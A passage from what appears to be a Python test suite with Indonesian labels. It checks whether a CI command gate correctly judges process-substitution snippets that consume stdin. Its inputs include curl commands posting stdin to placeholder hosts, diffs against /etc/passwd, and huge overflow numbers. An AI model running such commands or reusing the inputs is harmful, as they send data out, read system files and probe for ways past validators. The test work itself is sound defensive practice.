                        '> >(flock -E 99999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999 /tmp/lk cat; cat >> "$GITHUB_OUTPUT")',
                        'flock -E digit raksasa tak lagi crash gerbang', True)

    skenario_substitusi(tmp, 'sub1889',
                        '> >(tree -oL abc 2 --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree bundel -oL kini dinilai menguras', False)

    skenario_substitusi(tmp, 'sub1890',
                        '> >(ssh -p +22 host; cat >> "$GITHUB_OUTPUT")',
                        'ssh port bertanda + kini dinilai menguras', False)

    skenario_substitusi(tmp, 'sub1891',
                        '> >(node --no-use-largepages -; cat >> "$GITHUB_OUTPUT")',
                        'node negasi opsi enum kini dinilai mati', True)

    skenario_substitusi(tmp, 'sub1892',
                        '> >(node --expose-gc; cat >> "$GITHUB_OUTPUT")',
                        'node --expose-gc kini dinilai menguras', False)

    skenario_substitusi(tmp, 'sub1893',
                        '> >(diff -Uabc - -; cat >> "$GITHUB_OUTPUT")',
                        'diff -U nilai konteks asing ditolak (Audit 2822)', True)

    skenario_substitusi(tmp, 'sub1894',
                        '> >(tar -cb20 -f - /etc/hostname; cat >> "$GITHUB_OUTPUT")',
                        'bundel tar berdigit dikenali walk utama (Audit 2823)', True)

    skenario_substitusi(tmp, 'sub1895',
                        '> >(timeout infinity cat -; cat >> "$GITHUB_OUTPUT")',
                        'timeout infinity diterima biner, ditolak gerbang (Audit 2824)', False)

    skenario_substitusi(tmp, 'sub1896',
                        '> >(awk -v print=1 \'{print}\' -; cat >> "$GITHUB_OUTPUT")',
                        'awk -v nama terlarang mawk ditolak (Audit 2825)', True)

    skenario_substitusi(tmp, 'sub1897',
                        '> >(perl -V; cat >> "$GITHUB_OUTPUT")',
                        'perl -V informasional tak menguras (Audit 2826)', True)

    skenario_substitusi(tmp, 'sub1898',
                        '> >(sort --out --help; cat >> "$GITHUB_OUTPUT")',
                        'singkatan opsi bernilai menelan --help (Audit 2827)', False)

    skenario_substitusi(tmp, 'sub1899',
                        '> >(curl -o --max-time -d @- http://127.0.0.1/; cat >> "$GITHUB_OUTPUT")',
                        'curl -o menelan --max-time sebagai nilainya (Audit 2828)', False)

    skenario_substitusi(tmp, 'sub1900',
                        '> >(cmp -nabc - -; cat >> "$GITHUB_OUTPUT")',
                        'cmp -n merekat asing ditolak (Audit 2829)', True)

    skenario_substitusi(tmp, 'sub1901',
                        '> >(dd bs=99999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999 if=-; cat >> "$GITHUB_OUTPUT")',
                        'faktor ukuran dd berdigit ribuan tak lagi meledakkan gerbang (Audit 2832)', True)

    skenario_substitusi(tmp, 'sub1902',
                        '> >(join -1 99999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999 - j2.txt; cat >> "$GITHUB_OUTPUT")',
                        'nomor field join berdigit ribuan tak lagi meledakkan gerbang (Audit 2833)', False)

    skenario_substitusi(tmp, 'sub1903',
                        '> >(node --watch=x -; cat >> "$GITHUB_OUTPUT")',
                        'node --watch=<nilai> kini dinilai menguras (Audit 2834)', False)

    skenario_substitusi(tmp, 'sub1904',
                        '> >(node --prof=x -; cat >> "$GITHUB_OUTPUT")',
                        'boolean V8 --prof diberi =nilai kini ditolak gerbang (Audit 2835)', True)

    skenario_substitusi(tmp, 'sub1905',
                        '> >(sftp -b - -P abc host; cat >> "$GITHUB_OUTPUT")',
                        'port sftp tak sah kini ditolak gerbang (Audit 2838)', True)

    skenario_substitusi(tmp, 'sub1906',
                        '> >(node --test -; cat >> "$GITHUB_OUTPUT")',
                        'operand - dalam mode --test node kini tak dinilai stdin (Audit 2839)', True)

    skenario_substitusi(tmp, 'sub1907',
                        '> >(join -0 - -; cat >> "$GITHUB_OUTPUT")',
                        'join -0 kini ditolak gerbang (Audit 2842)', True)

    skenario_substitusi(tmp, 'sub1908',
                        '> >(tree --fromtabfile; cat >> "$GITHUB_OUTPUT")',
                        'tree --fromtabfile kini dinilai menguras (Audit 2843)', False)

    skenario_substitusi(tmp, 'sub1909',
                        '> >(tree --fromfile daftar.txt; cat >> "$GITHUB_OUTPUT")',
                        'operand berkas --fromfile kini tak dinilai stdin (Audit 2844)', True)

    skenario_substitusi(tmp, 'sub1910',
                        '> >(tree --bogus --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'opsi panjang tree tak dikenal kini membunuh model gerbang (Audit 2845)', True)

    skenario_substitusi(tmp, 'sub1911',
                        '> >(tree --hintro --fromfile; cat >> "$GITHUB_OUTPUT")',
                        '--fromfile tertelan --hintro kini tak dinilai mode stdin (Audit 2846)', True)

    skenario_substitusi(tmp, 'sub1912',
                        '> >(diff3 -A - f2 f3; cat >> "$GITHUB_OUTPUT")',
                        'diff3 -A bendera kini tak menelan operand stdin (Audit 2847)', False)

    skenario_substitusi(tmp, 'sub1913',
                        '> >(diff3 --width=10 - f2 f3; cat >> "$GITHUB_OUTPUT")',
                        'opsi khas-diff --width kini ditolak untuk diff3 (Audit 2848)', True)

    skenario_substitusi(tmp, 'sub1914',
                        '> >(diff -W abc - f2; cat >> "$GITHUB_OUTPUT")',
                        'nilai -W diff tak sah kini ditolak gerbang (Audit 2849)', True)

    skenario_substitusi(tmp, 'sub1915',
                        '> >(diff -A 2 - f2; cat >> "$GITHUB_OUTPUT")',
                        'opsi hantu diff -A kini ditolak gerbang (Audit 2850)', True)

    skenario_substitusi(tmp, 'sub1916',
                        '> >(diff3 -L - f2 f3; cat >> "$GITHUB_OUTPUT")',
                        'diff3 -L kini bernilai di model gerbang (Audit 2851)', True)

    skenario_substitusi(tmp, 'sub1917',
                        '> >(curl --data-b @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'singkatan sumber stdin curl kini diselesaikan walk kedua (Audit 2852)', False)

    skenario_substitusi(tmp, 'sub1918',
                        '> >(curl -sd @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'bundel pendek curl kini diurai walk kedua (Audit 2853)', False)

    skenario_substitusi(tmp, 'sub1919',
                        '> >(curl --header -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        '-d @- sebagai nilai opsi lain kini bukan sumber stdin (Audit 2854)', True)

    skenario_substitusi(tmp, 'sub1920',
                        '> >(curl -- -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'terminator -- menghentikan pindai sumber stdin curl (Audit 2855)', True)

    skenario_substitusi(tmp, 'sub1921',
                        '> >(node --max-lazy=abc -; cat >> "$GITHUB_OUTPUT")',
                        'anggota _MAX_V8 node kini divalidasi nilainya (Audit 2856)', True)

    skenario_substitusi(tmp, 'sub1922',
                        '> >(diff3 --show-a -L lab - f2 f3; cat >> "$GITHUB_OUTPUT")',
                        'diff3 singkatan --show-a kini dinilai menguras (Audit 2858)', False)

    skenario_substitusi(tmp, 'sub1923',
                        '> >(diff3 --lab lab - f2 f3; cat >> "$GITHUB_OUTPUT")',
                        'diff3 singkatan --lab tanpa mode kini ditolak (Audit 2858)', True)

    skenario_substitusi(tmp, 'sub1924',
                        '> >(diff3 --show- -L lab - f2 f3; cat >> "$GITHUB_OUTPUT")',
                        'diff3 singkatan ambigu --show- kini ditolak (Audit 2858)', True)

    skenario_substitusi(tmp, 'sub1925',
                        '> >(node --no-jitless=x -; cat >> "$GITHUB_OUTPUT")',
                        'node negasi boolean V8 bernilai kini ditolak (Audit 2859)', True)

    skenario_substitusi(tmp, 'sub1926',
                        '> >(node --no-trace-deopt=x -; cat >> "$GITHUB_OUTPUT")',
                        'node negasi trace boolean bernilai kini ditolak (Audit 2859)', True)

    skenario_substitusi(tmp, 'sub1927',
                        '> >(join -o auto - j2.txt; cat >> "$GITHUB_OUTPUT")',
                        'join -o auto kini dinilai menguras (Audit 2868)', False)

    skenario_substitusi(tmp, 'sub1928',
                        '> >(join -o auto,1.1 - j2.txt; cat >> "$GITHUB_OUTPUT")',
                        'join -o campuran auto tetap ditolak (Audit 2868)', True)

    skenario_substitusi(tmp, 'sub1929',
                        '> >(node --test -- -; cat >> "$GITHUB_OUTPUT")',
                        'node mode uji sesudah -- kini ditolak (Audit 2860)', True)

    skenario_substitusi(tmp, 'sub1930',
                        '> >(tree --fromfile -Z; cat >> "$GITHUB_OUTPUT")',
                        'tree opsi pendek tak sah kini ditolak di walk fromfile (Audit 2861)', True)

    skenario_substitusi(tmp, 'sub1931',
                        '> >(tree --fromfile --infofile -; cat >> "$GITHUB_OUTPUT")',
                        'tree --infofile - kini ditolak di walk fromfile (Audit 2862)', True)

    skenario_substitusi(tmp, 'sub1932',
                        '> >(node --inspect=80 -; cat >> "$GITHUB_OUTPUT")',
                        'node --inspect port kecil kini ditolak (Audit 2863)', True)

    skenario_substitusi(tmp, 'sub1933',
                        '> >(node --inspect= -; cat >> "$GITHUB_OUTPUT")',
                        'node --inspect kosong kini ditolak (Audit 2863)', True)

    skenario_substitusi(tmp, 'sub1934',
                        '> >(join -j abc - -; cat >> "$GITHUB_OUTPUT")',
                        'join -j nilai asing kini ditolak (Audit 2864)', True)

    skenario_substitusi(tmp, 'sub1935',
                        '> >(join --bogus - -; cat >> "$GITHUB_OUTPUT")',
                        'join opsi panjang tak dikenal kini ditolak (Audit 2865)', True)

    skenario_substitusi(tmp, 'sub1936',
                        '> >(join --separator , - -; cat >> "$GITHUB_OUTPUT")',
                        'join --separator hantu kini ditolak (Audit 2865)', True)

    skenario_substitusi(tmp, 'sub1937',
                        '> >(join --header=x - -; cat >> "$GITHUB_OUTPUT")',
                        'join bendera panjang bernilai = kini ditolak (Audit 2866)', True)

    skenario_substitusi(tmp, 'sub1938',
                        '> >(join - -; cat >> "$GITHUB_OUTPUT")',
                        'join dua operand stdin kini ditolak (Audit 2867)', True)

    skenario_substitusi(tmp, 'sub1939',
                        '> >(diff --label x -; cat >> "$GITHUB_OUTPUT")',
                        'diff label dengan operand kurang kini ditolak (Audit 2869)', True)

    skenario_substitusi(tmp, 'sub1940',
                        '> >(diff3 - f2; cat >> "$GITHUB_OUTPUT")',
                        'diff3 operand kurang kini ditolak (Audit 2869)', True)

    skenario_substitusi(tmp, 'sub1941',
                        '> >(diff --label a --label b --label c - f2; cat >> "$GITHUB_OUTPUT")',
                        'diff label berlebih kini ditolak (Audit 2870)', True)

    skenario_substitusi(tmp, 'sub1942',
                        '> >(diff --bogus - f2; cat >> "$GITHUB_OUTPUT")',
                        'diff opsi panjang tak dikenal kini ditolak (Audit 2871)', True)

    skenario_substitusi(tmp, 'sub1943',
                        '> >(curl --v X -d @- http://a; cat >> "$GITHUB_OUTPUT")',
                        'curl awalan ambigu himpunan penuh kini ditolak (Audit 2872)', True)

    skenario_substitusi(tmp, 'sub1944',
                        '> >(curl --vers -d @- http://a; cat >> "$GITHUB_OUTPUT")',
                        'curl singkatan informatif kini ditolak (Audit 2873)', True)

    skenario_substitusi(tmp, 'sub1945',
                        '> >(curl --fail=x -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl bendera panjang diberi =nilai kini ditolak (Audit 2882)', True)

    skenario_substitusi(tmp, 'sub1946',
                        '> >(curl --data=@- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl bentuk --opsi=nilai bernilai pun ditolak di curl < 8.16 (Audit 2882)', True)

    skenario_substitusi(tmp, 'sub1947',
                        '> >(tree --sort zzz --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree nilai --sort asing kini ditolak (Audit 2883)', True)

    skenario_substitusi(tmp, 'sub1948',
                        '> >(tree --prune=x --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree bendera panjang diberi =value kini ditolak (Audit 2884)', True)

    skenario_substitusi(tmp, 'sub1949',
                        '> >(diff --brief=x - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff bendera panjang diberi =value kini ditolak (Audit 2885)', True)

    skenario_substitusi(tmp, 'sub1950',
                        '> >(diff3 --merge=x - f2 f3; cat >> "$GITHUB_OUTPUT")',
                        'diff3 bendera panjang diberi =value kini ditolak (Audit 2885)', True)

    skenario_substitusi(tmp, 'sub1951',
                        '> >(curl --retry abc -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl nilai numerik --retry asing kini ditolak (Audit 2886)', True)

    skenario_substitusi(tmp, 'sub1952',
                        '> >(curl --limit-rate abc -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl nilai --limit-rate asing kini ditolak (Audit 2886)', True)

    skenario_substitusi(tmp, 'sub1953',
                        '> >(diff --color=zzz - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff nilai --color asing kini ditolak (Audit 2887)', True)

    skenario_substitusi(tmp, 'sub1954',
                        '> >(diff --horizon-lines=abc - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff nilai --horizon-lines asing kini ditolak (Audit 2887)', True)

    skenario_substitusi(tmp, 'sub1955',
                        '> >(sdiff --text=x - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'sdiff bendera panjang diberi =value kini ditolak (Audit 2894)', True)

    skenario_substitusi(tmp, 'sub1956',
                        '> >(curl --proxy http://p:8080 -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --proxy bernilai kini dikenali, -d @- menguras (Audit 2896)', False)

    skenario_substitusi(tmp, 'sub1957',
                        '> >(curl --rate 5/seconds -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --rate satuan awalan huruf kecil sah, -d @- menguras (Audit 2897)', False)

    skenario_substitusi(tmp, 'sub1958',
                        '> >(curl --rate 5/SEC -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --rate satuan huruf besar mati di biner, tak menguras (Audit 2897)', True)

    skenario_substitusi(tmp, 'sub1959',
                        '> >(curl -C 100 -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl -C offset>0 campur -d: -d @- terkuras lebih dulu, konflik akhir-urai (Audit 2898; dikoreksi Audit 2952)', False)

    skenario_substitusi(tmp, 'sub1960',
                        '> >(curl -C 100 -G -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl -C offset>0 dengan -G membatalkan campuran data, -d @- menguras (Audit 2898)', False)

    skenario_substitusi(tmp, 'sub1961',
                        '> >(sdiff --tabsize=abc - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'sdiff --tabsize nilai tak sah kini ditolak (Audit 2899)', True)

    skenario_substitusi(tmp, 'sub1962',
                        '> >(sdiff --wid=abc - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'sdiff singkatan --wid=abc kini diselesaikan dan ditolak (Audit 2900)', True)

    skenario_substitusi(tmp, 'sub1963',
                        '> >(curl --tls-max 1.4 -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --tls-max di luar enum kini ditolak (Audit 2901)', True)

    skenario_substitusi(tmp, 'sub1964',
                        '> >(curl --hostpubmd5 abc -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --hostpubmd5 panjang salah kini ditolak (Audit 2902)', True)

    skenario_substitusi(tmp, 'sub1965',
                        '> >(curl --form abc -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --form tanpa = kini ditolak (Audit 2903)', True)

    skenario_substitusi(tmp, 'sub1966',
                        '> >(diff --exclude - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff --exclude terpisah: nilai - tertelan opsi, tak menguras (Audit 2904)', True)

    skenario_substitusi(tmp, 'sub1967',
                        '> >(curl --max-filesize 9223372036854775807k -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --max-filesize luapan sufiks kini ditolak (Audit 2907)', True)

    skenario_substitusi(tmp, 'sub1968',
                        '> >(curl --max-redirs -0 -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --max-redirs -0 sah kini diterima, -d @- menguras (Audit 2908)', False)

    skenario_substitusi(tmp, 'sub1969',
                        '> >(curl --max-time 0x10 -d @- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'curl --max-time heksadesimal sah kini diterima, -d @- menguras (Audit 2909)', False)

    skenario_substitusi(tmp, 'sub1970',
                        '> >(curl --form a=b -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        'konflik metode curl form+data: -d @- terkuras lebih dulu, konflik akhir-urai (Audit 2916; dikoreksi Audit 2952)', False)

    skenario_substitusi(tmp, 'sub1971',
                        '> >(curl --retry \' 5\' -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        'nilai numerik curl berawalan spasi sah di biner: gerbang gagal (Audit 2917)', False)

    skenario_substitusi(tmp, 'sub1972',
                        '> >(curl --buffer -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        'bendera positif --buffer dikenal gerbang: gerbang gagal (Audit 2918)', False)

    skenario_substitusi(tmp, 'sub1973',
                        '> >(diff -F regex - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff -F terpisah menelan pola, operand - menguras: gerbang gagal (Audit 2919)', False)

    skenario_substitusi(tmp, 'sub1974',
                        '> >(diff --tabsize 8 - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff --tabsize terpisah menelan nilai, operand - menguras: gerbang gagal (Audit 2920)', False)

    skenario_substitusi(tmp, 'sub1975',
                        '> >(diff --wid 130 - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'singkatan --wid menelan nilai di vonis akhir: gerbang gagal (Audit 2921)', False)

    skenario_substitusi(tmp, 'sub1976',
                        '> >(curl --rate 1001/s -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        'rate di atas plafon 1000/detik mati di biner: gerbang lolos (Audit 2924)', True)

    skenario_substitusi(tmp, 'sub1977',
                        '> >(curl --tlsauthtype XXX -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        'tlsauthtype selain SRP mati di biner: gerbang lolos (Audit 2925)', True)

    skenario_substitusi(tmp, 'sub1978',
                        '> >(curl --parallel -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        'bendera persis --parallel bukan singkatan --parallel-max: gerbang gagal (Audit 2926)', False)

    skenario_substitusi(tmp, 'sub1979',
                        '> >(curl --dns-servers 8.8.8.8 -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        'dns-servers tak didukung build libcurl: gerbang lolos (Audit 2927)', True)

    skenario_substitusi(tmp, 'sub1980',
                        '> >(curl --next -d @- https://example.com/; cat >> "$GITHUB_OUTPUT")',
                        '--next tanpa URL pendahulu mati di biner: gerbang lolos (Audit 2928)', True)

    skenario_substitusi(tmp, 'sub1981',
                        '> >(diff --old-group-format fmt - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'nama format grup nyata dikenal gerbang: gerbang gagal (Audit 2929)', False)

    skenario_substitusi(tmp, 'sub1982',
                        '> >(sdiff --diff-program - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'sdiff --diff-program menelan nilai: gerbang lolos (Audit 2930)', True)

    skenario_substitusi(tmp, 'sub1983',
                        '> >(sdiff --out - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'singkatan --out menelan nilai juga di pas operand: gerbang lolos (Audit 2931)', True)

    skenario_substitusi(tmp, 'sub1984',
                        '> >(sdiff /etc/hosts /etc/passwd -; cat >> "$GITHUB_OUTPUT")',
                        'sdiff 3 operand mati extra operand: gerbang lolos (Audit 2932)', True)

    skenario_substitusi(tmp, 'sub1985',
                        '> >(sdiff -o /tmp/o.txt - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'sdiff -o menolak operand stdin secara eksplisit: gerbang lolos (Audit 2933)', True)

    skenario_substitusi(tmp, 'sub1986',
                        '> >(diff3 -m - /etc/hosts /etc/passwd; cat >> "$GITHUB_OUTPUT")',
                        'diff3 -m operand pertama stdin mati failed to reopen: gerbang lolos (Audit 2934)', True)

    skenario_substitusi(tmp, 'sub1987',
                        '> >(diff --unified - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff --unified tanpa nilai: token berikut operand stdin (Audit 2939)', False)

    skenario_substitusi(tmp, 'sub1988',
                        '> >(diff -m - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff -m huruf tak dikenal membunuh biner (Audit 2940)', True)

    skenario_substitusi(tmp, 'sub1989',
                        '> >(curl -W -d @- http://127.0.0.1:9/; cat >> "$GITHUB_OUTPUT")',
                        'curl -W huruf tak dikenal membunuh biner (Audit 2941)', True)

    skenario_substitusi(tmp, 'sub1990',
